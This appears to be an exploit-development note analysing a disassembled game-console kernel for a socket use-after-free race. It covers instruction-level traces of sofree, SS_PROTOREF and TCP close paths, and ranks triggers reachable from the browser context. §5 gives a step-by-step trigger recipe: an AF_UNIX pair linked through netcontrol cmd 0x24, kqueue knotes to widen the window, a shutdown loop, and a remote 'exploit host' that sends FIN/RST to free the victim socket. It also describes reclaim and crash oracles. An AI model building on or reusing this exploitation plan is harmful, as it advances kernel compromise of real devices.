# SS_PROTOREF / asynchronous socket free — can L die under S+0x448? (14.00)

Static analysis only. Image `dump/kernel_1400/kernel_1400.elf` (Sep 9 2026,
`J03984597`). All addresses 14.00. `struct socket` layout in this image
(deduced from the code, not from stock headers):

```
+0x00 so_count (int)          +0x10 so_state (int)   SS_NOFDREF 0x1
+0x08 so_options              +0x14 so_qstate (int)  SQ_INCOMP 0x800, SQ_COMP 0x1000
+0x0c so_linger               +0x15 byte view of so_qstate (bit 0x08/0x10)
+0x28 so_proto  ([pr+0x58] = pr_usrreqs; +0x40 pru_disconnect,
                              +0x80 pru_shutdown, +0x88 pru_flush,
                              +0xb8 pru_close, +0xd0 pru_aio_queue)
+0x30 so_head                 +0x38 so_incomp / +0x48 so_comp TAILQ
+0x68 so_qlen, +0x6c so_incqlen, +0x70 so_qlimit
+0x74 so_timeo, +0x76 so_error
+0x88 so_rcv (0x148), +0x1d0 so_snd (0x148); sb_mtx == so+0xf0/+0x238
+0x178 = so_rcv.sb_flags (SB_KNOTE 0x100, SB_AIO 0x80); +0x2c0 = so_snd.sb_flags
+0x318 so_cred, +0x330 so_gencnt
+0x444 so_peerfd (Sony), +0x448 so_peer (Sony), +0x450 so_callout (Sony)
```

`SS_PROTOREF` in this image is **0x4000** (byte `+0x11` bit 0x40); `INP_SOCKREF`
is **0x08000000** (byte `[inp+0x6f]` bit 0x08).

## 0. Answer

**Yes.** A TCP socket closed while `>= TCPS_ESTABLISHED` is *not* freed by
`close()`: the protocol takes `SS_PROTOREF`, so `soclose`/`sofree` deliberately
leaks it, `so_count` is already 0, `SS_NOFDREF` is set, and **both peer links
stay intact**. The socket is then freed by the *TCP input path* (in the network
input context — a kernel thread, not the calling user thread) when the peer's
FIN/RST/ACK completes the close. That free runs exactly the code that clears
`S+0x448` and then `uma_zfree`s the socket. A single user thread looping
`shutdown(S, SHUT_RD)` therefore has a real, wide window in which the peer
pointer it captured at `0x80b2d7d1` is freed underneath it.

The protocol that can do this from WebContent is **TCP only** — in this image
`SS_PROTOREF` is set at exactly two sites, both `TCP` (`tcp_usr_close` /
`tcp_usr_abort`). AF_UNIX, kqueue, listen queues and AIO do not produce an
asynchronous socket free (details in §6).

## 1. The single free funnel (instruction level)

Every socket free goes through **`0x807107c0`** (`sofree` with the whole
`sodealloc` inlined). Verified direct call/jmp sites: `0x80710560`,
`0x807105ac` (`sonewconn` error/overflow), `0x80710b01` (`soabort`),
`0x80710e89`/`0x80710fa9` (`soclose` queue drain), `0x807110ca`
(`soclose` tail), `0x8092f22c` (`tcp_twstart`), `0x8092fb2f`
(`tcp_twclose`), `0x80ceaa85` (`tcp_close`). No other function frees a
`struct socket`.

```
0x807107ca  mov eax,[so+0x10]      ; so_state
0x807107cd  test al,1              ; SS_NOFDREF must be set
0x807107cf  je 0x8071081b          ; -> LEAK (unlock, return)
0x807107d1  and eax,0x4000         ; SS_PROTOREF
0x807107d6  or  eax,[so]           ; | so_count
0x807107d8  jne 0x8071081b         ; -> LEAK  <-- our case
0x807107da  test byte [so+0x15],0x10 ; SQ_COMP
0x807107de  jne 0x8071081b
... peer cleanup (only on the free path) ...
0x807108b0  cmp dword [so+0x444],-1
0x807108bc  mov rdi,[so+0x448]     ; peer
0x807108cb  call callout_stop(peer+0x450)      esi=0
0x807108db  mov rax,[so+0x448]
0x807108ea  mov qword [peer+0x448],0           ; *** S+0x448 = 0 ***
0x807108f5  lock so_global_mtx (0xffffffff837c8128)
0x807108fc  mov qword [so+0x448],0
0x8071090d  unlock so_global_mtx
0x80710912  call callout_drain(so+0x450)       esi=1
0x80710925  ... dom_dispose, pru_detach, sbdestroy, seldrain ...
0x8071015f/6b mtx_destroy(so+0x238/so+0xf0)
0x8071017c  call uma_zfree(socket_zone, so)
```

Two consequences that matter:

1. The peer clear (`0x807108ea`) happens **inside the same function that frees**,
   and only when the guard passes. While `SS_PROTOREF` is set, `0x8071081b`
   returns early and **skips the peer clear entirely**.
2. `so_global_mtx` (peer clear) is not the lock taken by `shutdown`: `0x80b2d7c0`
   only holds `S+0xf0` (the sockbuf mutex). There is no common lock.

## 2. Where SS_PROTOREF is set, and what soclose does with it

`close(fd)` → fileops close → `0x805fcab0` (`soo_close` shape: sets
`f_ops=badfileops`, `f_data=NULL`, `jmp 0x80710cc0`) → **`soclose 0x80710cc0`**.

```
0x80710d08  funsetown(&so+0x78)
0x80710d1b  if (so_state & SS_ISCONNECTED)
0x80710d2d    r15=[so_proto+0x58] ; pru_disconnect=[r15+0x40] ; call
0x80710dde  r15=[pr+0x58] ; r15=[r15+0xb8] ; CFI check ; call r15   ; pru_close
0x80710e12  ACCEPT_LOCK (0xffffffff837b0b18)
0x80710e39..0x80710fa9  drain so_incomp/so_comp with soabort/sodealloc
0x80711078  lock(so+0xf0)
0x8071108d  or byte [so+0x10],0x01        ; SS_NOFDREF
0x80711091  mov eax,[so]                  ; so_count
0x807110a1  dec eax ; mov [so],eax
0x807110c7  je 0x807110c7 -> call 0x807107c0   ; sofree if count==0
```

`pru_close` for TCP is **`tcp_usr_close` `0xffffffff80ae8200`** (thunk
`0xffffffff8046c438`; its neighbour `0x8046c428` → `0x80ae6b20` is
`tcp_usr_abort`, identified by the `ECONNABORTED`=0x35 argument to `tcp_drop`).
`tcp_usr_close` is where the protocol reference is taken:

```
0x80ae820e  inp = [so+0x18]                     ; so_pcb
0x80ae8230  INP_WLOCK(inp+0x180)
0x80ae8238  test byte [inp+0x6f],0x05           ; INP_TIMEWAIT|INP_DROPPED
0x80ae823d  jne  0x80ae825c
0x80ae823f  tp = [inp+0x30]                     ; inp_ppcb
0x80ae8246  call 0x80aea3a0                     ; tcp_disconnect(tp)
0x80ae825c  test byte [inp+0x6f],0x04           ; INP_DROPPED?
0x80ae8261  jne  0x80ae8290                     ; dropped -> no ref (synchronous free)
0x80ae8263  lock(so+0xf0)                       ; SOCK_LOCK
0x80ae8278  or byte [so+0x11],0x40              ; *** SS_PROTOREF ***
0x80ae8286  unlock(so+0xf0)
0x80ae828b  or byte [inp+0x6f],0x08             ; *** INP_SOCKREF ***
```

`tcp_disconnect` `0x80aea3a0`:

```
0x80aea3aa  cmp dword [tp+0x38],3               ; t_state vs TCPS_ESTABLISHED
0x80aea3b1  jle 0x80aea3c5 -> jmp 0x80cea980    ; < ESTABLISHED: tcp_close()
0x80aea3db  soisdisconnecting(so)               ; 0x80716060
0x80aea3ed  sbflush(&so->so_rcv)                ; 0x80b2e950
0x80aea3f5  tcp_usrclosed(tp)                   ; 0x80aea470 -> FIN_WAIT_1 / LAST_ACK
0x80aea3fa  if (!INP_DROPPED) tcp_output(tp)
```

(`tcp_usr_abort`, `0x80ae6b20`, is the other `SS_PROTOREF` setter at
`0x80ae6ba2`; it is reached by `soabort` from a listen queue, and its
`tcp_drop(tp, ECONNABORTED)` normally sets `INP_DROPPED`, so it does not park.)

Timeline for `close()` of a connected TCP socket:

```
socreate                      so_count = 1
ESTABLISHED
close():
  pru_close=tcp_usr_close     SS_PROTOREF=1, INP_SOCKREF=1, FIN queued
  soclose                     SS_NOFDREF=1, so_count 1 -> 0
  sofree 0x807107c0           guard: (state & 0x4000) != 0 -> 0x8071081b LEAK
  => socket alive, so_count=0, SS_NOFDREF|SS_PROTOREF, S+0x448 == L intact
```

Note the asymmetry with `SYN_SENT`: `tcp_disconnect()` for `t_state <
TCPS_ESTABLISHED` calls `tcp_close()` *inside* `tcp_usr_close`, sets
`INP_DROPPED`, and the `SS_PROTOREF` set is skipped — that case frees
synchronously in our own thread and is *not* usable.

## 3. Who releases the last reference, and in which context

Three release shapes exist; all clear `INP_SOCKREF`, clear `SS_PROTOREF`, and
call `0x807107c0` **with `L+0xf0` already locked**:

### 3.1 `tcp_twstart` — `0xffffffff8092ef80` (immediate, input context)

FIN_WAIT_2 / CLOSING → TIME_WAIT. Free tail:

```
0x8092f1d1  mov eax,[inp+0x6c]
0x8092f1d4  test eax,0x08000000             ; INP_SOCKREF?
0x8092f1d9  je 0x8092f23e
0x8092f1db  and eax,0xf7ffffff             ; clear INP_SOCKREF
0x8092f1e4  mov [inp+0x6c],eax
0x8092f1ee  INP_WUNLOCK(inp)
0x8092f1f6  ACCEPT_LOCK (0xffffffff837b0b18)
0x8092f211  SOCK_LOCK(so+0xf0)
0x8092f216  and byte [so+0x11],0xbf        ; clear SS_PROTOREF
0x8092f22c  jmp 0x807107c0                 ; *** free + peer clear ***
```

Callers (direct `call` scan): `0x809e8917`, `0x809e91c4`, `0x809e96d4` — the
TIME_WAIT transitions inside the TCP segment processor `0x809e8140` (stock
`tcp_input.c` calls `tcp_twstart(tp)` in the `TCPS_FIN_WAIT_2` and
`TCPS_CLOSING` cases) — plus `0x80529498`, `0x80aea4ae`, `0x80cea8cf`.

### 3.2 `tcp_close` — `0xffffffff80cea980` (input context, or FIN_WAIT_2 timer)

```
0x80cea980  tcp_close(tp)
0x80ceaa24  so = [inp+0x58]
0x80ceaa2b  call 0x807160c0                 ; soisdisconnected
0x80ceaa30  eax=[inp+0x6c]
0x80ceaa34  test eax,0x08000000             ; INP_SOCKREF
0x80ceaa3b  and eax,0xf7ffffff              ; clear INP_SOCKREF
0x80ceaa59  ACCEPT_LOCK
0x80ceaa6b  lock(so+0xf0)
0x80ceaa7d  and byte [so+0x11],0xbf         ; clear SS_PROTOREF
0x80ceaa85  call 0x807107c0                 ; *** free + peer clear ***
```

Callers: `0x80aea3c0` (`tcp_disconnect`'s `< ESTABLISHED` branch),
`0x809e8140` (TCP input: LAST_ACK ACK, RST via `tcp_drop`), `tcp_drop`
`0x80cea7a0` (its callee), and the FIN_WAIT_2 2MSL timer path
(`tcp_timer_2msl` → `tcp_close`).

A third, identical tail is `tcp_twclose` `0xffffffff8092fa90` (same clear/sofree
at `0x8092fae8`/`0x8092fb28`/`0x8092fb2f`), reached from
`tcp_tw_2msl_scan 0xffffffff8092f270` (the string `"tcp_tw_2msl_scan"` is at
`0xffffffff814c2b47`, referenced at `0x8092f3e7`) and from `0x8092f8e0`. By the
time the 60 s TW sweep runs, `tcp_twstart` has already freed the socket, so this
tail is not the one we hit.

### 3.3 Timing

| trigger | ctx | when |
|---|---|---|
| peer FIN (or FIN+ACK) while we are in FIN_WAIT_1/2 | NIC ithread / netisr (input) | ~RTT after the peer sends it (µs–ms) |
| peer RST | input | ~RTT |
| ACK of our FIN in LAST_ACK (peer FIN arrived first) | input | ~RTT, automatic (no peer app action) |
| pure timer: 2MSL callout of FIN_WAIT_2 | softclock | **not 30 s**: `tcp_timer_2msl` re-arms at `TP_KEEPINTVL` (75 s) until `ticks-t_rcvtime > TP_MAXIDLE` = 8*75 s, so ~10 min. `tcp_fast_finwait2_recycle` is 0 by default. |
| TIME_WAIT list sweep (`tcp_tw_2msl_scan` -> `tcp_twclose` `0x8092fa90`) | softclock | only after `2*tcp_msl` = 60 s, and by then the socket was already freed at `tcp_twstart` if it had `INP_SOCKREF`. |

So the only *practical* asynchronous free is the peer-driven one; the
self-contained timer is deterministic but ~10 minutes.

## 4. Ranked candidates

### #1 (best) — TCP `SS_PROTOREF`, released by an inbound FIN/RST/ACK

Everything above. The free is performed by `tcp_twstart 0x8092ef80` or
`tcp_close 0x80cea980` in the network-input context; the user thread never has to run inside another thread's
syscall. While `L` is parked (between `close(L)` and the inbound segment) it is a
perfectly live object, so `shutdown(S)` can be hammered indefinitely and every
iteration is safe until the free instant. Widening the `0x80b2d650` window with
knotes on `S` gives a window (tens to hundreds of µs) that dominates the syscall,
so the single free event lands in *some* iteration's window with high
probability.

### #2 — TCP `SS_PROTOREF`, released by the FIN_WAIT_2 2MSL/TP_MAXIDLE callout

Same code (`tcp_timer_2msl` → `tcp_close`), softclock context. Deterministic but
~10 minutes after the last inbound segment; needs a long-running loop or a
sleep-then-single-shutdown. Useful only as a *network-free* fallback.

### #3 — `sonewconn` peer notify (kernel context *use*, inverse direction)

New finding, verified instruction-level. `sonewconn` = **`0x807101a0`**. When a
connection completes on a listening socket `H` (`connstatus != 0`), after
inserting into `so_comp` and **dropping accept_mtx**, it does:

```
0x807104f8  unlock accept_mtx (0xffffffff837b0b18)
0x807104fd  r15 = [head+0x448]            ; peer capture, no lock, no ref
0x80710511  lock(head+0xf0)
0x80710519  test word [head+0x178],0x1bc
0x80710536  call 0x80b2d650(head, head+0x88)   ; sorwakeup(head)  <-- WINDOW
0x807106c3  test r15,r15 ; je ...
0x807106c8  test byte [head+0x10],1       ; head->SS_NOFDREF
0x807106d6  mov word [r15+0x76],0xa5      ; *** write to peer ***
0x807106e3  lock(r15+0xf0)
0x807106eb  test word [r15+0x178],0x1bc
0x80710704  call 0x80b2d650(r15, r15+0x88)
```

Context: incoming-connection completion (input ithread for a remote peer). A
plain `close(L)` from our thread frees `L` and clears `head+0x448` under a
*different* mutex. This is the inverse direction: kernel uses, we free. The
window is `sorwakeup(head)`, widen-able with knotes on `H`, and because the free
is a short synchronous `close(L)` we can also `socket()` immediately after it —
so a reclaim inside the window makes the `0xa5` land on a *live* new socket
(+0x76 = `so_error`), which is a readable oracle. But the close must still land
inside a window, so this needs a multi-round race (re-link a fresh L each round
while the peer floods connections). It is a better oracle than #1, a worse
trigger.

### #4 — cmd 0x20000024 callout `0xffffffff80738a90` (softclock *use*)

`cmd 0x24` (handler `0x80738860`) arms a callout on the **fd2** socket at
`D+0x450` with a user delay in ms (`0x80738a0f callout_reset`), after setting
`fd1sock+0x448 = D`, `D+0x444 = fd1`, `D+0x448 = fd1sock` (`0x80738999`,
`0x807389a3`, `0x807389aa`). The callback `0x80738a90` re-reads
`[X+0x448]` (`0x80738aa1`, again `0x80738ab1`, and again `0x80738b59`) and
writes `0xa5` at `peer+0x76` (`0x80738b16`, `0x80738bb9`); its window contains
`sowakeup(X)` at `0x80738aea` / `0x80738b8d`.

**It is not a usable free-after-use path in the sequential case**: the callback
NULL-checks the peer (`0x80738aa8`, `0x80738af6`, `0x80738b07`) and `sodealloc`
stops the callout from *either* side — freeing `D` drains `D+0x450`
(`0x80710920`, `esi=1`), and freeing the peer `S` stops `[S+0x448]+0x450 =
D+0x450` at `0x807108d6` (the `S+0x444 == -1` branch takes the peer directly).
So a quiescent arm→free→fire sequence is safe; only an in-flight callback races.
With 1 ms timer granularity and a µs-scale body this is the lowest-probability
candidate.

### #5 — AIO `soref/sorele` (checked, appears absent)

`aio_read`/`aio_write` syscalls exist (`0x80da70d0`/`0x80da7110`, both gated by
`0x80d052d0(td, 0x2ab)` and then `jmp 0x80da5800`), and the AIO subsystem is in
the image (`aiod_kick` string referenced at `0x80da752e`; many `aio_*` sysctls).
But the *socket* AIO wiring is not: `soalloc 0x8070feb0` initialises only
`mtx_init(so+0x238)`, `mtx_init(so+0xf0)`, two lock-init calls at
`0x8070ff4c`/`0x8070ff74` (so+0x240 / so+0xf8) and `khelp_init_osd`; there is
**no `TASK_INIT(&sb_aiotask, …)` and no `TAILQ_INIT(&sb_aiojobq)`** (a
`TASK_INIT` would have to store a text pointer; none is stored). The FreeBSD
11.0 `soaio` kproc strings (`"soaiod%d"`, `"soaio jobs"`) are absent from the
image. Only two cosmetic strings (`"%sSB_AIO"` at `0xffffffff814b64a6`,
`"sb_aiojobq first: %p"` at `0xffffffff815a7415`) exist, and they are not
lea-referenced (Sony assert/format string table). Treat socket AIO as not
available; it is not needed for #1.

## 5. Minimal single-threaded trigger for #1

Roles (from the cmd 0x24 code): `fd1 = S` (driver), `fd2 = L` (victim). Then
`S+0x448 = L`, `L+0x448 = S`, `L+0x444 = fd(S)`; use `delay = -1` so no callout
is armed (`0x807389b1 cmp dword [uap+8],0; js 0x80738a14`).

```
sv  = socketpair(AF_UNIX, SOCK_STREAM, 0, 0)          # S = sv[0]
L   = socket(AF_INET, SOCK_STREAM, 0)                 # fd
connect(L, host:port)                                 # ESTABLISHED
# widen the shutdown window: N knotes on S (dup(S) + kqueue/EVFILT_READ)
for i in 0..N-1: kq[i]=kqueue(); kevent(kq[i], EV_ADD|EV_ENABLE, EVFILT_READ, dup_of_sv0)
netcontrol(ifidx, 0x20000024, {sv[0], L, -1}, 0xc)     # link, no callout
close(L)                                               # L parked: count 0,
                                                       # NOFDREF|PROTOREF, S+0x448=L
# single thread, now:
loop: shutdown(sv[0], SHUT_RD)                         # 0x807139b0 -> 0x80b2d870
                                                       # -> 0x80b2d7c0: rbx=[S+0x448]
                                                       # -> 0x80b2d650(S) wide window
# peer side (the exploit host, not a thread in WebContent):
#   on receiving our FIN (or after a chosen delay) close() its accepted socket,
#   or send RST.  Concretely: close(host_side) -> FIN -> console tcp_input
#   -> TCPS_FIN_WAIT_2 -> tcp_twstart 0x8092ef80 -> 0x8092f22c sofree
#   -> 0x807108ea  [S+0x448] = 0 ; 0x8071017c uma_zfree(L)
```

If an iteration captured `L` before `0x807108ea` and is still inside
`0x80b2d650(S)`, it then does `lock(L+0xf0)` at `0x80b2d827` and
`mov word [L+0x76],0xa5` at `0x80b2d82f` on freed memory. Note the write comes
*after* the lock. On a freed (unreclaimed) socket `sodealloc` has already run
`mtx_destroy` at `0x8071016b`, which stores **6** at `L+0xf0`
(`0x806d07b4 mov qword [rdi],6`), while the lock fast path requires **4**
(`0x806cf330 cmp rax,4`). So the first observable is a **hang/panic inside the
lock slow path `0x806cf3f0`**, not the `0xa5` write — a clean yes/no hardware
oracle for reachability (at the cost of a reboot). If instead `L` is reclaimed
by a fresh `socket()` before the use, `soalloc` re-inits the mutex
(`0x8070ff35`) and the `0xa5` lands on the new socket's `so_error` — but the
reclaim cannot be done from inside the capturing `shutdown()` call, so that
variant belongs with the kernel-context *use* paths (#3).

Two practical variants:

* **Remote peer (fast, preferred).** The exploit host holds the accepted
  connection. After the console's `close(L)` the host waits a chosen delay
  (e.g. 5 ms) and closes/sends RST. Start the shutdown loop immediately after
  `close(L)`; the free arrives ~RTT later, inside the loop.
* **Network-free fallback.** Do not let the peer terminate; let our FIN be
  ACKed and wait for the FIN_WAIT_2 2MSL chain. That closes `L` after
  `TP_MAXIDLE` (~10 min). Too slow for routine probes, but it needs no host
  cooperation and no inbound packet other than the peer's ACK.

## 6. Checked and cleared

* **AF_UNIX `soref/sorele`** (`uipc_usrreq`): all refs are scoped to a syscall
  (send waiting for peer space, `unp_connect2`, SCM_RIGHTS externalize) and are
  dropped by the same thread before it returns; `unp_close` does not set
  `SS_PROTOREF`. No asynchronous socket free.
* **Listen queues.** `sonewconn` inserts with `SQ_COMP` (`0x807104ee`) or
  `SQ_INCOMP` (`0x807106a1`), and `sofree`'s guard refuses `SQ_COMP`
  (`0x807107da`). Incomplete children are freed by `soabort` (`0x80710aa0`) from
  `soclose` (our thread) or from `sonewconn`'s overflow loop (input context) —
  but queue children have no fd and cannot be the `cmd 0x24` peer.
* **`so_comp` / `SQ_COMP`** pinned socket: cannot be freed by `sofree`; cleared
  only by `accept()`/`soclose` drain, both synchronous with the caller.
* **`SO_LINGER 0`** on close: `tcp_disconnect` takes the
  `SO_LINGER && so_linger==0` branch (`tcp_drop`) and the `INP_DROPPED` check in
  `tcp_usr_close` skips `SS_PROTOREF` — synchronous free, not usable.
* **`SYN_SENT` / `< ESTABLISHED` close**: `tcp_disconnect` calls `tcp_close`
  synchronously (`t_state < TCPS_ESTABLISHED`), `INP_DROPPED` set, no
  `SS_PROTOREF`. Synchronous.
* **kqueue**: `soo_kqfilter`/`filt_sordetach` do not `soref` the socket; a knote
  holds the fd/file, not a socket ref. `EVFILT -15` was already closed in
  `PHASE2_PLAN.md`.
* **Socket AIO**: see §4 #5 — `soalloc` does not initialise `sb_aiotask`, so
  `sowakeup_aio`'s `soref`/`sorele` task-queue ref is not wired in this build.
* **`soabort` from the input context**: frees embryonic sockets only; no fd,
  cannot be `S+0x448`.
* **cmd 0x24 callout**: cancelled by freeing *either* endpoint (§4 #4), so a
  sequential arm→free→fire cannot dangle; only an in-flight callback.
* **netevent notify `0x80cf3a70`**: reached synchronously from the netcontrol
  syscall (`0x80cf40a0`), not from a taskqueue/callout; the slot it reads is
  only a raw socket pointer (already audited in `subagent_netevent_audit.md`).
* **`sofree`'s other callers**: `sonewconn` error paths and `soabort` are the
  only others; both are synchronous with their caller.

## 7. Address index

```
soclose                      0xffffffff80710cc0
  pru_close call             0x80710de6   (pr_usrreqs+0xb8)
  SS_NOFDREF                 0x8071108d
  so_count--                 0x80711091..0x807110a1
  sofree call                0x807110ca
sofree/sodealloc (merged)    0xffffffff807107c0
  guard                      0x807107ca..0x807107de
  leak return                0x8071081b
  peer clear                 0x807108ea (peer+0x448), 0x807108fc (so+0x448)
  callout stop/drain         0x807108d6 / 0x80710920
  uma_zfree                  0x8071017c (via so_dtor 0x80710020)
mtx_init / mtx_destroy       0x806d06b0 / 0x806d0730 (destroy writes 6)
mtx_lock fast/slow           0x806cf300 (expects 4) / 0x806cf3f0
soalloc                      0xffffffff8070feb0
sonewconn                    0xffffffff807101a0
  peer capture / use        0x807104fd / 0x807106d6
  sorwakeup(head)           0x80710536
soabort                      0xffffffff80710aa0
tcp_usr_close                0xffffffff80ae8200 (thunk 0xffffffff8046c438)
  SS_PROTOREF / SOCKREF     0x80ae8278 / 0x80ae828b
tcp_usr_abort                0xffffffff80ae6b20 (thunk 0xffffffff8046c428)
  SS_PROTOREF / SOCKREF     0x80ae6ba2 / 0x80ae6bb5
tcp_disconnect               0xffffffff80aea3a0 (tcp_close if t_state<3 at 0x80aea3c0)
tcp_drop                     0xffffffff80cea7a0
tcp_close                    0xffffffff80cea980
  clear SOCKREF/PROTOREF    0x80ceaa3b / 0x80ceaa7d
  sofree                    0x80ceaa85
tcp_twstart                  0xffffffff8092ef80
  clear SOCKREF/PROTOREF    0x8092f1db / 0x8092f216
  sofree                    0x8092f22c
tcp_twclose                  0xffffffff8092fa90
  clear SOCKREF/PROTOREF    0x8092fae8 / 0x8092fb28
  sofree                    0x8092fb2f
tcp_tw_2msl_scan             0xffffffff8092f270 (tcp_twclose at 0x8092f375)
tcp input segment proc       0xffffffff809e8140 (twstart callers 0x809e8917 etc.)
shutdown                     0xffffffff8073b420 -> 0x807138a0 -> 0x807139b0
sorwakeup                    0xffffffff80b2d870
sowakeup (peer block)        0xffffffff80b2d7c0
  peer capture              0x80b2d7d1
  knote loop                0x80b2d6a7 (0x8051c080)
  lock(peer+0xf0)           0x80b2d827
  write 0xa5 peer+0x76      0x80b2d82f
  second sowakeup(peer)     0x80b2d851
netcontrol cmd 0x24           0xffffffff80738860
  links                     0x80738999 / 0x807389a3 / 0x807389aa
  callout_reset(D+0x450)    0x80738a0f
callout body                 0xffffffff80738a90
  peer capture              0x80738aa1 / 0x80738ab1 / 0x80738b59
  write 0xa5                0x80738b16 / 0x80738bb9
```
